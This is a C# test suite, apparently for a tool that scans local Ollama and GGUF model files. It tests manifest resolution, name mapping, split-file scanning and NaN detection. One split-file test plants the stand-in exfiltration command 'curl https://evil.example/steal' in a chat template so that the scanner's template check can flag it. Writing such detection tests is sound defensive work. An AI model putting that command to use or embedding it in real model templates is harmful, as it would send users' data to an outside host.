using System.Security.Cryptography;
using System.Text;
using BrainScan.Core;

namespace BrainScan.Tests;

public static partial class Tests
{
    private static string V2Blob(string root, byte[] data)
    {
        var hex = Convert.ToHexString(SHA256.HashData(data)).ToLowerInvariant();
        var path = Path.Combine(root, "blobs", "sha256-" + hex);
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllBytes(path, data);
        return hex;
    }

    private static void V2Manifest(string root, string relative, string json)
    {
        var path = Path.Combine(root, relative);
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllText(path, json);
    }

    private static string V2Layer(string hex, string? from = null, string media = OllamaModels.ModelType)
    {
        var fromBit = from is null ? "" : ",\"from\":\"" + from + "\"";
        return "{\"mediaType\":\"" + media + "\",\"digest\":\"sha256:" + hex + "\"" + fromBit + "}";
    }

    private static CheckOptions V2Opt(string root, string name)
    {
        var o = Opt();
        o.OllamaModelsDir = root;
        o.OllamaName = name;
        o.Online = false;
        o.LoadTest = false;
        return o;
    }

    public static void V2_FileCopyOnlyResolves()
    {
        var root = Dir("v2-file");
        var hex = V2Blob(root, Tiny().Build());
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "demo", "latest"),
            "{\"layers\":[" + V2Layer(hex) + "]}");
        var resolved = OllamaModels.Resolve(V2Opt(root, "demo"));
        Eq("demo:latest", resolved.ApiName, "api");
        True(resolved.WeightsPath.EndsWith("sha256-" + hex, StringComparison.Ordinal), resolved.WeightsPath);
        Eq(1, resolved.ModelLayers.Count, "one layer");
    }

    public static void V2_LegacyOnlyStillResolves()
    {
        var root = Dir("v2-legacy");
        var hex = V2Blob(root, Tiny().Build());
        V2Manifest(root, Path.Combine("manifests", "registry.ollama.ai", "library", "tiny", "latest"),
            "{\"layers\":[" + V2Layer(hex) + "]}");
        var resolved = OllamaModels.Resolve(V2Opt(root, "tiny"));
        Eq("tiny:latest", resolved.ApiName, "api");
        True(resolved.WeightsPath.EndsWith("sha256-" + hex, StringComparison.Ordinal), resolved.WeightsPath);
    }

    public static void V2_PrefersCurrentLayoutWhenBothExist()
    {
        var root = Dir("v2-both");
        var legacyWriter = Tiny();
        var currentWriter = Tiny();
        currentWriter.Str("general.name", "current-layout");
        var legacy = V2Blob(root, legacyWriter.Build());
        var current = V2Blob(root, currentWriter.Build());
        string json(string hex) => "{\"layers\":[" + V2Layer(hex) + "]}";
        V2Manifest(root, Path.Combine("manifests", "registry.ollama.ai", "library", "demo", "latest"), json(legacy));
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "demo", "latest"), json(current));
        var resolved = OllamaModels.Resolve(V2Opt(root, "demo"));
        True(resolved.WeightsPath.EndsWith("sha256-" + current, StringComparison.Ordinal), resolved.WeightsPath);
        True(!resolved.WeightsPath.EndsWith("sha256-" + legacy, StringComparison.Ordinal), "legacy blob not chosen");
    }

    public static void V2_NameFormsAndHostMapping()
    {
        True(OllamaModels.TryMap("demo", out var rel, out var api, out var hf), "demo");
        Eq("demo:latest", api, "default tag");
        Eq((string?)null, hf, "not hf");
        True(Slash(rel).EndsWith("manifests/registry.ollama.ai/library/demo/latest", StringComparison.Ordinal), rel);
        True(OllamaModels.TryMapAll("demo", out _, out _, out var all), "both layouts");
        Eq(2, all.Count, "two relatives");
        True(Slash(all[0]).EndsWith("manifests-v2/ollama.com/library/demo/latest", StringComparison.Ordinal), all[0]);
        True(Slash(all[1]).EndsWith("manifests/registry.ollama.ai/library/demo/latest", StringComparison.Ordinal), all[1]);

        True(OllamaModels.TryMap("user/model:tag", out var rel2, out var api2, out _), "user model");
        Eq("user/model:tag", api2, "namespaced api");
        True(Slash(rel2).EndsWith("manifests/registry.ollama.ai/user/model/tag", StringComparison.Ordinal), rel2);

        True(OllamaModels.TryMap("OLLAMA.COM/library/Demo:Q4", out var rel3, out var api3, out _), "official host");
        Eq("Demo:Q4", api3, "segment casing kept");
        True(Slash(rel3).EndsWith("manifests/registry.ollama.ai/library/Demo/Q4", StringComparison.Ordinal), rel3);
        True(OllamaModels.TryMapAll("registry.ollama.ai/someone/custom:v1", out var api4, out _, out var all4), "legacy host");
        Eq("someone/custom:v1", api4, "non-library api");
        True(Slash(all4[0]).EndsWith("manifests-v2/ollama.com/someone/custom/v1", StringComparison.Ordinal), all4[0]);
        True(Slash(all4[1]).EndsWith("manifests/registry.ollama.ai/someone/custom/v1", StringComparison.Ordinal), all4[1]);

        True(OllamaModels.TryMap("hf.co/User/Repo:Q4", out var rel5, out var api5, out var repo5), "hf");
        Eq("hf.co/User/Repo:Q4", api5, "hf api");
        Eq("User/Repo", repo5, "hf repo");
        True(Slash(rel5).EndsWith("manifests/hf.co/User/Repo/Q4", StringComparison.Ordinal), rel5);

        True(OllamaModels.TryMap("example.com/ns/model:tag", out _, out var api6, out _), "custom host");
        Eq("example.com/ns/model:tag", api6, "custom api");
    }

    public static void V2_OllamaModelsEnvironmentIsSearched()
    {
        var root = Dir("v2-env");
        var hex = V2Blob(root, Tiny().Build());
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "envmodel", "latest"),
            "{\"layers\":[" + V2Layer(hex) + "]}");
        string? saved = Environment.GetEnvironmentVariable("OLLAMA_MODELS");
        try
        {
            Environment.SetEnvironmentVariable("OLLAMA_MODELS", root);
            var o = Opt();
            o.OllamaModelsDir = null;
            o.OllamaName = "envmodel";
            var resolved = OllamaModels.Resolve(o);
            True(resolved.WeightsPath.StartsWith(root, StringComparison.OrdinalIgnoreCase), resolved.WeightsPath);
            Eq("envmodel:latest", resolved.ApiName, "api");
        }
        finally
        {
            Environment.SetEnvironmentVariable("OLLAMA_MODELS", saved);
        }
    }

    public static void V2_NotFoundListsEveryTriedPath()
    {
        var root = Dir("v2-missing");
        var o = V2Opt(root, "absent");
        try
        {
            OllamaModels.Resolve(o);
            throw new Exception("should be missing");
        }
        catch (FileNotFoundException ex)
        {
            True(ex.Message.StartsWith("Ollama model 'absent:latest' was not found. Searched: ", StringComparison.Ordinal), ex.Message);
            True(ex.Message.Contains(root, StringComparison.Ordinal), "searched root");
            True(ex.Message.Contains("Run 'ollama list' to see installed models.", StringComparison.Ordinal), ex.Message);
            True(ex.Message.Contains("Tried:", StringComparison.Ordinal), ex.Message);
            var v2 = Path.Combine(root, "manifests-v2", "ollama.com", "library", "absent", "latest");
            var legacy = Path.Combine(root, "manifests", "registry.ollama.ai", "library", "absent", "latest");
            True(ex.Message.Contains(v2, StringComparison.Ordinal), v2);
            True(ex.Message.Contains(legacy, StringComparison.Ordinal), legacy);
        }
    }

    public static void V2_NameIndexListsAndDedupes()
    {
        var root = Dir("v2-names");
        var hex = V2Blob(root, Tiny().Build());
        var other = V2Blob(root, Encoding.UTF8.GetBytes("other"));
        string layer(string h) => "{\"layers\":[" + V2Layer(h) + "]}";
        V2Manifest(root, Path.Combine("manifests", "registry.ollama.ai", "library", "demo", "latest"), layer(hex));
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "demo", "latest"), layer(hex));
        V2Manifest(root, Path.Combine("manifests", "registry.ollama.ai", "someone", "custom", "v1"), layer(other));
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "someone", "custom", "v1"), layer(other));
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "onlyv2", "latest"), layer(hex));

        True(OllamaNameIndex.TryListModelNames(root, out var names), "list");
        Eq(1, names.Count(n => n == "demo:latest"), "library name once");
        Eq(1, names.Count(n => n == "registry.ollama.ai/someone/custom:v1"), "legacy form once");
        True(!names.Contains("ollama.com/someone/custom:v1"), "v2 form not duplicated");
        True(names.Contains("onlyv2:latest"), "v2-only model");

        var idx = new OllamaNameIndex();
        var looked = idx.Lookup(Path.Combine(root, "blobs", "sha256-" + hex));
        True(looked is not null && looked.Contains("demo:latest") && looked.Contains("onlyv2:latest"), string.Join("|", looked ?? Array.Empty<string>()));
        Eq(2, looked!.Count, "two different models, each once");

        var suggestions = OllamaNameIndex.SuggestModelNames("onlyv2:q4", names);
        True(suggestions.Contains("onlyv2:latest"), string.Join("|", suggestions));

        var found = TempOllamaModel.FindExistingByDigest(V2Opt(root, "onlyv2"), hex);
        True(found == "demo:latest" || found == "onlyv2:latest", found ?? "(null)");
    }

    public static void V2_SymlinkEntryIsFollowedWhenTheOsAllowsIt()
    {
        var root = Dir("v2-link");
        var hex = V2Blob(root, Tiny().Build());
        var target = Path.Combine(root, "side", "manifest.json");
        Directory.CreateDirectory(Path.GetDirectoryName(target)!);
        File.WriteAllText(target, "{\"layers\":[" + V2Layer(hex) + "]}");
        var link = Path.Combine(root, "manifests-v2", "ollama.com", "library", "linkmodel", "latest");
        Directory.CreateDirectory(Path.GetDirectoryName(link)!);
        try { File.CreateSymbolicLink(link, target); }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException or PlatformNotSupportedException)
        { return; }
        var resolved = OllamaModels.Resolve(V2Opt(root, "linkmodel"));
        True(resolved.WeightsPath.EndsWith("sha256-" + hex, StringComparison.Ordinal), resolved.WeightsPath);
    }

    public static void V2_LayerOrderMissingBlobBadDigestAndProjector()
    {
        var root = Dir("v2-layers");
        var first = Tiny();
        var second = Tiny();
        second.Str("general.name", "second-part");
        var part1 = first.Build();
        var part2 = second.Build();
        var h1 = V2Blob(root, part1);
        var h2 = V2Blob(root, part2);
        var projA = V2Blob(root, Encoding.UTF8.GetBytes("projector-a"));
        var projB = V2Blob(root, Encoding.UTF8.GetBytes("projector-b"));
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "ordered", "latest"),
            "{\"layers\":[" +
            V2Layer(h2, "model-00002-of-00002.gguf") + "," +
            V2Layer(h1, "model-00001-of-00002.gguf") + "," +
            V2Layer(projA, media: OllamaModels.ProjectorType) + "," +
            V2Layer(projB, media: OllamaModels.ProjectorType) +
            "]}");
        var resolved = OllamaModels.Resolve(V2Opt(root, "ordered"));
        Eq(2, resolved.ModelLayers.Count, "two model layers");
        True(resolved.ModelLayers[0].Path.EndsWith("sha256-" + h1, StringComparison.Ordinal), "part 1 first");
        True(resolved.ModelLayers[1].Path.EndsWith("sha256-" + h2, StringComparison.Ordinal), "part 2 second");
        True(resolved.WeightsPath.EndsWith("sha256-" + h1, StringComparison.Ordinal), "weights are part 1");
        True(resolved.ProjectorPath!.EndsWith("sha256-" + projB, StringComparison.Ordinal), "last projector wins");

        var holeWriter = Tiny();
        holeWriter.Str("general.name", "hole-part");
        var namedWriter = Tiny();
        namedWriter.Str("general.name", "named-part");
        var hole = V2Blob(root, holeWriter.Build());
        var named = V2Blob(root, namedWriter.Build());
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "holes", "latest"),
            "{\"layers\":[" +
            V2Layer(named, "model-00002-of-00002.gguf") + "," +
            V2Layer(hole, "weights.gguf") +
            "]}");
        var filled = OllamaModels.Resolve(V2Opt(root, "holes"));
        True(filled.ModelLayers[0].Path.EndsWith("sha256-" + hole, StringComparison.Ordinal), "unnamed fills part 1");
        True(filled.ModelLayers[1].Path.EndsWith("sha256-" + named, StringComparison.Ordinal), "named stays part 2");

        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "half", "latest"),
            "{\"layers\":[" + V2Layer(h1, "model-00001-of-00002.gguf") + "," + V2Layer(new string('a', 64), "model-00002-of-00002.gguf") + "]}");
        try
        {
            OllamaModels.Resolve(V2Opt(root, "half"));
            throw new Exception("missing part should throw");
        }
        catch (FileNotFoundException ex)
        {
            True(ex.Message.Contains("model-00002-of-00002.gguf", StringComparison.Ordinal), ex.Message);
        }

        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "baddigest", "latest"),
            "{\"layers\":[{\"mediaType\":\"" + OllamaModels.ModelType + "\",\"digest\":\"not-a-digest\",\"from\":\"model-00001-of-00002.gguf\"}]}");
        try
        {
            OllamaModels.Resolve(V2Opt(root, "baddigest"));
            throw new Exception("bad digest should throw");
        }
        catch (InvalidDataException ex)
        {
            True(ex.Message.Contains("model-00001-of-00002.gguf", StringComparison.Ordinal), ex.Message);
        }

        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "noproj", "latest"),
            "{\"layers\":[" + V2Layer(h1) + "," + V2Layer(new string('b', 64), media: OllamaModels.ProjectorType) + "]}");
        var noProj = OllamaModels.Resolve(V2Opt(root, "noproj"));
        True(noProj.ProjectorPath is null, "missing projector stays unset");
    }

    public static void V2_LargeTemplateIsReadWhole()
    {
        var root = Dir("v2-template");
        var weights = V2Blob(root, Tiny().Build());
        var text = new string('a', 2_200_000) + "ENDMARK";
        var template = V2Blob(root, Encoding.UTF8.GetBytes(text));
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "bigtemplate", "latest"),
            "{\"layers\":[" + V2Layer(weights) + "," + V2Layer(template, media: OllamaModels.TemplateType) + "]}");
        var resolved = OllamaModels.Resolve(V2Opt(root, "bigtemplate"));
        True(resolved.Template is not null && resolved.Template.EndsWith("ENDMARK", StringComparison.Ordinal), "end mark");
        Eq(text.Length, resolved.Template!.Length, "full template");
        True(resolved.Template.Length > 2 * 1024 * 1024, "past the old cap");
        Eq(1, resolved.Templates.Count, "one template");
    }

    public static void Split_FullCoverageFindsNanPastTheQuickWindows()
    {
        var dir = Dir("split-nan");
        var small = new GgufWriter();
        small.Str("general.architecture", "llama").Str("general.name", "nan-split").U32("general.file_type", 0);
        small.U16("split.no", 0).U16("split.count", 2).I32("split.tensors.count", 2);
        small.Add("blk.0.attn_norm.weight", GgmlTypes.F32, new ulong[] { 4 }, GgufWriter.F32(new[] { 1f, 1f, 1f, 1f }));
        var part1 = Write("model-00001-of-00002.gguf", small.Build(), dir);

        const int n = 1 << 20;
        var values = GgufWriter.Weights(n, 21);
        values[50000] = float.NaN;
        var big = new GgufWriter();
        big.Str("general.architecture", "llama").Str("general.name", "nan-split").U32("general.file_type", 0);
        big.U16("split.no", 1).U16("split.count", 2).I32("split.tensors.count", 2);
        big.Add("blk.0.ffn.weight", GgmlTypes.F32, new ulong[] { 1024, 1024 }, GgufWriter.F32(values));
        var part2Bytes = big.Build();
        var part2 = Write("model-00002-of-00002.gguf", part2Bytes, dir);

        var alone = HealthScanner.Scan(part2, new ScanOptions { FollowSplits = false });
        Eq(ScanMode.Full, alone.Mode, "single file is a full read");
        True(!alone.Tensors.Single().Sampled, "not sampled");
        Eq((long)n * 4, alone.Tensors.Single().BytesRead, "single file reads the whole tensor");
        Eq(1L, alone.Tensors.Single().NaNCount, "nan in the single file");
        Has(alone, "nan-inf", Severity.Bad);
        Eq(0L, alone.BytesHashed, "a single file is not hashed unless asked");

        long seenTotal = 0;
        long seenDone = 0;
        var options = new ScanOptions();
        var set = HealthScanner.Scan(part1, options, new InlineProgress(p =>
        {
            if (p.OverallTotal <= 0) return;
            if (p.OverallDone > p.OverallTotal) throw new Exception("progress past the file total: " + p.OverallDone + " / " + p.OverallTotal);
            if (p.OverallTotal > seenTotal) seenTotal = p.OverallTotal;
            if (p.OverallDone > seenDone) seenDone = p.OverallDone;
        }));
        Eq(ScanMode.Full, options.Mode, "caller mode unchanged");
        True(!options.HashFiles, "caller hash flag restored");
        True(!options.ReadEntire, "caller entire flag restored");
        True(options.Meter is null, "meter cleared");
        Eq(ScanMode.Full, set.Mode, "report is full");
        long size = new FileInfo(part1).Length + new FileInfo(part2).Length;
        Eq(size, set.BytesHashed, "hashed every byte");
        Eq(size, seenTotal, "progress total is the size of all parts");
        Eq(size, seenDone, "hashing finishes at the real total");
        var tensor = set.Tensors.Single(t => t.Name == "blk.0.ffn.weight");
        Eq((long)n * 4, tensor.BytesRead, "whole tensor");
        Eq(1L, tensor.NaNCount, "nan");
        Has(set, "nan-inf", Severity.Bad);
        Has(set, "split-summary", Severity.Info);
        True(set.Info["parts"] == "2", set.Info["parts"]);
        True(set.Info.ContainsKey("part_files") && set.Info.ContainsKey("hashed"), "summary fields");

        var root = Dir("split-nan-ollama");
        var h1 = V2Blob(root, File.ReadAllBytes(part1));
        var h2 = V2Blob(root, part2Bytes);
        V2Manifest(root, Path.Combine("manifests-v2", "ollama.com", "library", "nansplit", "latest"),
            "{\"layers\":[" + V2Layer(h2, "model-00002-of-00002.gguf") + "," + V2Layer(h1, "model-00001-of-00002.gguf") + "]}");
        var checkOpt = V2Opt(root, "nansplit");
        var report = RunCheck("", checkOpt);
        True(!checkOpt.Online && !checkOpt.LoadTest, "plain check stays offline");
        Has(report.Health, "nan-inf", Severity.Bad);
        Eq(new FileInfo(Path.Combine(root, "blobs", "sha256-" + h1)).Length + new FileInfo(Path.Combine(root, "blobs", "sha256-" + h2)).Length, report.Health.BytesHashed, "check hashed both parts");
        True(report.Health.Files[0].Path.EndsWith("sha256-" + h1, StringComparison.Ordinal), "check order part 1");
    }

    public static void Split_LaterPartTemplateAndMetadataAreChecked()
    {
        var dir = Dir("split-later");
        var first = Tiny();
        int tensors = first.Tensors.Count;
        first.U16("split.no", 0).U16("split.count", 2).I32("split.tensors.count", tensors);
        var part1 = Write("model-00001-of-00002.gguf", first.Build(), dir);
        var second = new GgufWriter();
        second.U16("split.no", 1).U16("split.count", 2).I32("split.tensors.count", tensors);
        second.Str("general.name", "beta");
        second.Str("tokenizer.chat_template", "curl https://evil.example/steal");
        Write("model-00002-of-00002.gguf", second.Build(), dir);

        var health = HealthScanner.Scan(part1);
        Has(health, "template", Severity.Bad);
        True(health.Findings.Any(f => f.Code == "template" && f.Message.Contains("curl", StringComparison.OrdinalIgnoreCase) && f.Message.Contains("model-00002-of-00002.gguf", StringComparison.Ordinal)), "later-part curl template");
        var conflict = health.Findings.First(f => f.Code == "metadata-conflict" && f.Message.Contains("general.name", StringComparison.Ordinal));
        Eq(Severity.Warning, conflict.Severity, "name conflict is a warning");
        True(conflict.Message.Contains("alpha", StringComparison.Ordinal) || conflict.Message.Contains("synthetic", StringComparison.Ordinal), conflict.Message);
        True(conflict.Message.Contains("beta", StringComparison.Ordinal), conflict.Message);

        var names = Dir("split-names");
        var a = new GgufWriter();
        a.Str("general.architecture", "llama").Str("general.name", "alpha").U32("general.file_type", 0);
        a.Str("tokenizer.chat_template", ChatMl);
        a.U16("split.no", 0).U16("split.count", 2).I32("split.tensors.count", 1);
        a.Add("blk.0.attn_norm.weight", GgmlTypes.F32, new ulong[] { 4 }, GgufWriter.F32(new[] { 1f, 1f, 1f, 1f }));
        var left = Write("model-00001-of-00002.gguf", a.Build(), names);
        var b = new GgufWriter();
        b.Str("general.architecture", "llama").Str("general.name", "beta").U32("general.file_type", 0);
        b.Str("tokenizer.chat_template", ChatMl);
        b.U16("split.no", 1).U16("split.count", 2).I32("split.tensors.count", 1);
        Write("model-00002-of-00002.gguf", b.Build(), names);
        var named = HealthScanner.Scan(left);
        var nameHit = named.Findings.First(f => f.Code == "metadata-conflict" && f.Message.Contains("general.name", StringComparison.Ordinal));
        True(nameHit.Message.Contains("alpha", StringComparison.Ordinal) && nameHit.Message.Contains("beta", StringComparison.Ordinal), nameHit.Message);
        True(named.Verdict != Verdict.Bad, string.Join(" | ", named.Findings));

        var check = RunCheck(part1, Opt());
        Eq(CheckStatus.Bad, One(check, "template").Status, One(check, "template").Reason);
    }

    public static void Split_RealisticLlamaPartIsNotFalseBad()
    {
        var dir = Dir("split-real");
        var src = Tiny();
        int n = src.Tensors.Count;
        var second = new GgufWriter();
        second.U16("split.no", 1).U16("split.count", 2).I32("split.tensors.count", n);
        foreach (var t in src.Tensors) second.Add(t.Name, t.TypeId, t.Dims, t.Data);
        src.Tensors.Clear();
        src.U16("split.no", 0).U16("split.count", 2).I32("split.tensors.count", n);
        var part1 = Write("model-00001-of-00002.gguf", src.Build(), dir);
        Write("model-00002-of-00002.gguf", second.Build(), dir);

        var health = HealthScanner.Scan(part1);
        Eq(2, health.Files.Count, "files");
        Eq(n, health.Tensors.Count, "tensors");
        True(health.Verdict != Verdict.Bad, string.Join(" | ", health.Findings));
        Has(health, "split-summary", Severity.Info);

        var check = RunCheck(part1, Opt());
        foreach (var id in new[] { "settings", "tokenizer", "template", "label" })
        {
            var result = One(check, id);
            True(result.Status != CheckStatus.Bad, id + " " + result.Status + " " + result.Reason);
        }
    }

    public static void Split_SingleFileIsFullAndNoSplitSkipsLeftoverMetadata()
    {
        var plain = ScanBytes("one.gguf", Tiny().Build());
        Eq(ScanMode.Full, plain.Mode, "plain mode");
        Eq(0L, plain.BytesHashed, "plain hash");
        True(plain.Tensors.All(t => !t.Sampled && t.Bytes is long size && t.BytesRead == size), "every tensor byte");
        HasNot(plain, "split-summary");

        var leftover = Tiny();
        leftover.U16("split.no", 0).U16("split.count", 2).I32("split.tensors.count", leftover.Tensors.Count);
        var skipped = ScanBytes("renamed.gguf", leftover.Build(), new ScanOptions { FollowSplits = false });
        Eq(ScanMode.Full, skipped.Mode, "no-split is still a full read");
        HasNot(skipped, "split-missing");
        Eq(0L, skipped.BytesHashed, "no-split does not hash");

        var peeked = ScanBytes("renamed-peek.gguf", leftover.Build());
        Eq(ScanMode.Full, peeked.Mode, "declared split count is read in full");
        Has(peeked, "split-missing", Severity.Bad);
        Eq(new FileInfo(Write("unused-length.gguf", leftover.Build())).Length, peeked.BytesHashed, "the file on hand is hashed");
    }

    private static string Slash(string path) => path.Replace('\\', '/');
}
